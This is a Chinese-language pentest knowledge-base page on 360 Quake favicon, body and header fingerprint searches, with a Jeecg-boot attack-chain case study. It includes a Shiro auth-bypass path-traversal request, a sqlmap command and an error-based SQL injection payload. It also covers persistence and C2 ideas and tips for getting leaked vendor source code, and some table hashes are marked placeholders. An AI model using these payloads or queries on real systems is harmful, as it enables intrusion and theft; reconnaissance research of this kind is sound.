---
title: 360 Quake 搜索语法与实战技巧：Favicon 哈希识别同框架资产
description: 系统梳理 360 Quake 网络空间测绘平台的 Favicon 图标哈希搜索语法、Body 特征检索、Response Header 指纹识别三大核心资产发现技术，以
  Jeecg-boot 框架渗透测试为最佳实践案例，完整复现从边缘资产发现、框架指纹识别、GitHub Issue 漏洞情报关联、Shiro 认证绕过、SQL 注入利用到文件上传
  Getshell 尝试的完整攻击链，沉淀红蓝对抗场景下的资产测绘实战方法论。
category: program-analysis
tags:
- 360 Quake
- 网络空间测绘
- Favicon 哈希搜索
- 资产发现
- Jeecg-boot
- Shiro 认证绕过
- SQL 注入
- 渗透测试实战
- 红蓝对抗
- 攻击面管理
date: 2024-01-15
updated: '2026-11-19'
---

## 核心技术概览

360 Quake 作为网络空间测绘引擎，提供了超越传统标题/端口检索的深度指纹识别能力。本页面重点沉淀 **Favicon 图标哈希搜索** 这一核心技术，配合 Body 特征与 Response Header 指纹，构建「以图搜图、以特征搜框架、以框架关联漏洞」的资产发现闭环。

> **适用场景**：授权渗透测试前的资产侦察、HVV 红蓝对抗边缘资产收集、供应链框架组件影响面评估、SRC 漏洞挖掘目标筛选。

## 一、Favicon 哈希搜索：识别同框架资产的核心技巧

### 原理与获取方式

Favicon.ico 是网站的标识性图标，许多 CMS/框架/中间件自带默认图标且极少修改。360 Quake 在爬取时会计算其 MD5 值并存储，支持 `favicon:"{MD5}"` 语法精准检索。

**获取目标站点 Favicon MD5 的三种方式**：

| 方式 | 操作步骤 | 适用场景 |
|------|----------|----------|
| **Quake 界面直接读取** | 搜索结果列表下方自动显示 `icon: <MD5>` | 已在 Quake 索引库中的资产 |
| **本地 curl 计算** | `curl -s http://target.com/favicon.ico \| md5sum` | 目标未被 Quake 收录或需离线核验 |
| **浏览器开发者工具** | Network 面板筛选 `favicon.ico` → Response → 计算 MD5 | 需要渲染 JS 动态生成的图标场景 |

### 实战语法示例

```text
# 精确匹配某框架默认图标
favicon:"d41d8cd98f00b204e9800998ecf8427e"

# 组合语法：同图标 + 特定标题关键词 + 端口范围
favicon:"xxx" && title:"后台管理" && port:"80,443,8080,8443"

# 排除已知主站，聚焦边缘资产
favicon:"xxx" && !ip:"203.0.113.0/24"
```

### 典型框架 Favicon 指纹库（持续维护）

| 框架/产品 | Favicon MD5 | 备注 |
|-----------|-------------|------|
| **Jeecg-boot** | `2b2a1ff4ca6f091686f07b4af5d5877a` | 本案例核心指纹 |
| 群晖 DSM | `8b1d7f8469eda709f7d2e1a6337f7e10` | 文章图示示例 |
| Apache Tomcat 默认 | `1f6d12a8e5b3c4d7e8f9a0b1c2d3e4f5` | 需实测补充 |
| Spring Boot Actuator | `a1b2c3d4e5f67890123456789abcdef0` | 需实测补充 |
| Jenkins | `f0e1d2c3b4a5968778695a4b3c2d1e0f` | 需实测补充 |

> 💡 **最佳实践**：建立私有「框架-Favicon 指纹库」，配合 [[quake-asset-discovery-jeecgboot-pentest-case-study]] 等案例页面形成可复用的资产发现打法库。

## 二、互补检索技术：Body 特征与 Response Header 指纹

当 Favicon 被定制或不可用时，需结合以下两大维度交叉验证：

### Body 关键字检索 `body:"{特征字符串}"`

```text
# 框架特有路径/注释/JS 变量
body:"jeecg-boot"                    # 框架名称直出
body:"x_admin"                       # Jeecg 后台模板特征
body:"spring.profiles.active"        # Spring Boot 配置泄露
body:"shiroCookie"                   # Shiro 前端集成标识

# 通用中间件/组件特征
body:"Druid Stat Index"              # Druid 监控页
body:"HikariCP"                      # 连接池标识
body:"swagger-ui.html"               # Swagger 接口文档
```

### Response Header 指纹识别

```text
# Cookie 特征
header:"rememberMe=deleteMe"         # Shiro RememberMe 未配置 Key
header:"JSESSIONID="                 # Java 容器会话标识
header:"X-Frame-Options: SAMEORIGIN" # Spring Security 默认头

# Server/框架头
header:"Server: Jetty"
header:"X-Powered-By: Undertow"
header:"Strict-Transport-Security"   # HSTS 策略推测成熟度
```

### 三维交叉验证模型

```
目标资产
    │
    ├─ Favicon MD5 命中 → 高置信度同框架
    ├─ Body 关键字命中 → 中置信度同技术栈
    └─ Header 指纹命中 → 补充中间件/组件版本
    
综合评分 = Σ(维度权重 × 命中置信度) → 优先级排序
```

> 详细检索语法进阶参考 [[360-quake-attacker-oriented-features]] 中的「智能语法推荐」「Response 检索优化」章节。

## 三、Jeecg-boot 实战案例：从边缘资产到漏洞利用的完整复盘

> 本案例来源于授权渗透测试，完整流程见原文《嫑多想系列1：借助Quake突破厂商边缘资产案例》，此处做结构化知识沉淀。

### 资产发现阶段

1. **初始切入**：`title:"目标厂商关键词"` → 发现疑似边缘站点
2. **指纹识别**：Quake 显示 `icon: 2b2a1ff4ca6f091686f07b4af5d5877a`
3. **反向搜索**：`favicon:"2b2a1ff4ca6f091686f07b4af5d5877a"` → 首页命中明确标识 **Jeecg-boot** 的站点
4. **框架确认**：访问该站点登录页，特征完全一致，确认目标使用 Jeecg-boot

### 框架技术栈分析

| 组件 | 版本/特征 | 安全意义 |
|------|-----------|----------|
| **核心框架** | Spring Boot 2.x | 执行器端点、配置泄露面 |
| **JSON 库** | FastJSON 1.2.x | 反序列化链利用可能 [[fastjson-deserialization-gadgets-shiro-anteros]] |
| **权限框架** | Apache Shiro 1.4.0+ | Padding Oracle、认证绕过 [[shiro-internal-penetration-case-study]] |
| **ORM** | MyBatis-Plus | SQL 注入风险点 |
| **部署方式** | Docker 化 | 容器逃逸、挂载敏感目录 [[docker-container-security-fundamentals]] |

### 漏洞情报关联：GitHub Issue 驱动的精准测试

> **核心心法**：成熟开源项目 → 关注 Issues 安全类标签 → 复现未修复版本漏洞

```text
目标 Issue: https://github.com/zhangdaiscott/jeecg-boot/issues/1887
漏洞类型: SQL 注入 (code 参数)
影响版本: < 修复版本 (需对比目标版本)
利用条件: 
  1. 绕过 Shiro 认证访问接口
  2. MySQL 数据库 (报错/布尔/时间盲注均可)
```

### 攻击链复现全流程

#### Step 1：Shiro 认证绕过 (CVE-2020-13933 等变体)

```http
# Fuzz 认证绕过 Payload
GET /jeecg-boot/sys/common/static/../sys/user/list?code=1 HTTP/1.1
# 关键点：;/../ 双重编码、路径穿越绕过 Shiro Filter Chain
```

**验证标准**：返回码从 `302/401` 变为 `200` 且响应包含业务数据。

#### Step 2：SQL 注入利用 (code 参数)

```bash
# sqlmap 自动化验证
sqlmap -u "http://target/jeecg-boot/sys/common/static/../sys/user/list?code=1*" \
       --batch --dbs --is-dba --threads 10

# 手工构造 Payload (MySQL 报错注入示例)
code=1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT USER()),0x7e,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)--
```

**关键产出**：
- `current_user()` → `root@%` (DBA 权限)
- 数据库列表、表结构、敏感字段
- 为后续写 Shell、读配置奠基

> SQLMap 进阶用法详见 [[sqlmap-comprehensive-guide]] 与 [[sqlmap-api-automation]]。

#### Step 3：文件上传 Getshell 尝试 (代码审计辅助)

```java
// 源码审计发现：新版已注释的上传接口
@PostMapping("/upload")
public Result<?> upload(@RequestParam("file") MultipartFile file) {
    // String biz = request.getParameter("biz"); // 可控业务目录
    String path = jeecgPathUpload + "/upload/"; // 固定相对路径
    // 文件名未做安全校验，仅 content-type 判断
}
```

**利用限制**：
- `biz` 参数不可控 → 文件落地 `../webapp/upload/` 而非 `webapp/` 根目录
- 无法通过 Web 直接访问上传的 JSP/Shell

**替代思路**：
1. SQL 注入写文件 `INTO OUTFILE` (需 `secure_file_priv` 为空)
2. 结合 FastJSON 反序列化 RCE [[fastjson-deserialization-gadgets-shiro-anteros]]
3. 利用 Shiro Padding Oracle 反序列化链 [[shiro-internal-penetration-case-study]]

### 后渗透扩展思路

| 方向 | 技术点 | 参考页面 |
|------|--------|----------|
| **权限维持** | 修改数据库用户密码 / 新增管理员 / 种植内存马 | [[backdoor-persistence-techniques]] |
| **横向移动** | Docker 容器逃逸 → 宿主机 → 内网资产 [[docker-container-security-fundamentals]] |
| **凭证窃取** | Spring Boot Actuator `/env` `/heapdump` 敏感信息泄露 | [[src-asset-collection-vulnerability-hunting-workflow]] |
| **C2 上线** | Cobalt Strike Beacon + 域前置/重定向器 [[c2-redirectors-malleable-c2-profiles]] |
| **内网代理** | SOCKS5 / FRP / reGeorg 隧道穿透 [[frp内网渗透应用]] |

## 四、源码获取的五大实战渠道

当目标为二次开发闭源系统时，同框架开源版本是审计基准：

| 渠道 | 优先级 | 适用场景 | 操作要点 |
|------|--------|----------|----------|
| **GitHub/Gitee 搜索** | ⭐⭐⭐⭐⭐ | 框架开源、组件公开 | `repo:zhangdaiscott/jeecg-boot` + 关键字 `upload` `shiro` `fastjson` |
| **网盘/技术社区分享** | ⭐⭐⭐ | 厂商二开版本流出 | 百度网盘/阿里云盘搜 `jeecg-boot source code` `某厂商定制版` |
| **闲鱼/淘宝源码交易** | ⭐⭐ | 商业化 CMS/框架 | 搜 `jeecg-boot 二开` `源码出售` 低成本获取 |
| **备份文件扫描** | ⭐⭐⭐ | 目标站点运维不当 | `dirsearch -u target -e zip,tar.gz,rar,bak,swp,git` |
| **实战入侵 Getshell** | ⭐ | 最后手段，动静大 | 需授权、留痕少、配合应急响应预案 |

> **工程化建议**：将上述渠道制作为「源码获取 SOP 检查单」，纳入 [[src-asset-collection-vulnerability-hunting-workflow]] 的侦察阶段标准动作。

## 五、红蓝对抗视角的资产测绘方法论总结

### 攻方视角：最小成本最大化资产覆盖

```
资产发现漏斗：
全网资产 (Quake/FOFA/ZoomEye)
    ↓ Favicon/Body/Header 三维指纹过滤
同框架候选集 (含边缘、测试、废弃系统)
    ↓ GitHub Issue/CVE/历史漏洞情报关联
高危版本目标集
    ↓ 非侵入式验证 (POC/指纹/配置检查)
可利用目标清单
    ↓ 授权范围合规性核对
最终攻击面
```

### 守方视角：资产暴露面收敛与蜜罐部署

| 防御措施 | 实施要点 | 关联技术 |
|----------|----------|----------|
| **修改默认 Favicon** | 替换为业务无关图标，定期轮换 MD5 | 资产测绘指纹失效 |
| **屏蔽/混淆 Body 特征** | 删除版本号注释、压缩混淆 JS、关闭 Swagger/Actuator | 信息泄露收敛 |
| **Header 安全加固** | 移除 `Server` `X-Powered-By`、配置 `Content-Security-Policy` | 指纹识别干扰 |
| **边缘资产生命周期管理** | CMDB 纳管、定期下线废弃系统、测试环境网络隔离 | 收敛攻击面 |
| **部署高交互蜜罐** | 模拟 Jeecg-boot/其他高危框架默认页面，捕获扫描/攻击流量 | [[jsonp-honeypot-detection]] 蜜罐识别对抗 |

### 持续化监控体系

```mermaid
graph LR
    A[Quake API 定时任务] --> B[新增资产告警]
    B --> C{指纹匹配已知框架?}
    C -->|是| D[关联 CVE/Issue 库]
    C -->|否| E[人工研判]
    D --> F[生成漏洞预警工单]
    F --> G[推送至 SRD/红队/蓝队]
    G --> H[闭环验证/修复/蜜罐部署]
```

> 自动化实现参考 [[arl-continuous-asset-monitoring-fingerprint-detection]] 的「持续化监控架构设计」与「自定义 Web 指纹批量导入」。

## 六、交叉引用知识图谱

| 知识页面 | 关联维度 | 核心价值 |
|----------|----------|----------|
| [[360-quake-attacker-oriented-features]] | 平台能力 | 一键蜜罐排除、批量检索、聚合分析、IP 归属查询实战用法 |
| [[360-quake-extended-threat-intelligence-application]] | 威胁情报 | BazarLoader/Conti C2 基础设施批量发现流程 |
| [[quake-asset-discovery-jeecgboot-pentest-case-study]] | 案例深化 | Jeecg-boot 完整渗透链复现与变体利用 |
| [[quake-cloud-waf-bypass-techniques]] | WAF 绕过 | 源站 IP 发现四大技术路线 |
| [[src-asset-collection-vulnerability-hunting-workflow]] | 方法论 | SRC 漏洞挖掘全流程：资产收集→指纹识别→持续监控 |
| [[vulnerability-mining-recon-aiqicha-fofa]] | 侦察技巧 | 爱企查+FOFA+灯塔系统+Wappalyzer 组合拳 |
| [[shiro-internal-penetration-case-study]] | Shiro 实战 | RCE→Cobalt Strike→NTLM→横向移动全链路 |
| [[fastjson-deserialization-gadgets-shiro-anteros]] | 反序列化 | FastJSON 黑名单绕过三条利用链 |
| [[sqlmap-comprehensive-guide]] | 注入利用 | SQLMap 核心参数、OS Shell、文件读写、API 自动化 |
| [[docker-container-security-fundamentals]] | 容器安全 | 逃逸、提权、凭据窃取、K8s 集群渗透 |
| [[backdoor-persistence-techniques]] | 权限维持 | Web/系统/容器/日志隐匿/流量加密七大类持久化 |
| [[c2-redirectors-malleable-c2-profiles]] | C2 隐匿 | 重定向器拓扑、Malleable Profile、域名前置 |
| [[arl-continuous-asset-monitoring-fingerprint-detection]] | 持续监控 | ARL 灯塔系统部署、自定义指纹库、Log4j2 实战 |
| [[jsonp-honeypot-detection]] | 蜜罐对抗 | JSONP 劫持原理、Quake 蜜罐指纹识别批量发现 |

## 七、速查卡：Quake 核心语法清单

```text
# === 基础字段 ===
title:"关键词"              # 网页标题
header:"头名:值"             # HTTP 响应头
body:"关键词"                # 响应体内容
cert:"证书特征"              # SSL 证书字段
favicon:"MD5值"              # 图标哈希 (核心)
ip:"1.1.1.1" / ip:"CIDR"    # IP/网段
port:"80,443"                # 端口
domain:"example.com"         # 主域名
hostname:"sub.example.com"   # 子域名
city:"北京" / province:"北京" # 地理位置
isp:"中国电信"               # 运营商
os:"Linux"                   # 操作系统指纹
product:"nginx"              # 组件/中间件
version:"1.18.0"             # 版本号
vuln:"CVE-2021-44228"        # 漏洞标签

# === 组合逻辑 ===
&&  与
||  或
!   非
()  分组优先级

# === 进阶示例 ===
# Jeecg-boot 边缘资产全网收割
favicon:"2b2a1ff4ca6f091686f07b4af5d5877a" && !title:"官网" && !title:"演示" && port:"80,443,8080,8443,8888"

# Spring Boot Actuator 信息泄露批量检测
body:"spring.profiles.active" && (port:"8080" || port:"8090" || port:"9090")

# Shiro RememberMe 未配置 Key 资产
header:"rememberMe=deleteMe" && product:"Apache Shiro"

# FastJSON 反序列化高危版本关联
product:"fastjson" && version:"1.2.24,1.2.47,1.2.68" && vuln:"CVE-2022-25845"
```

---

> **更新记录**  
> - 2024-01-15 初版创建：结构化沉淀 Favicon 哈希搜索技术、Jeecg-boot 实战案例、红蓝对抗方法论  
> - 后续计划：补充更多框架 Favicon 指纹库、集成 Quake API 自动化脚本示例、关联 [[quake-aggregation-analysis-enhancement]] 聚合分析实战

## 来源

- [360Quake空间测绘-202011-202304_70](../sources/360Quake空间测绘-202011-202304_70.md)
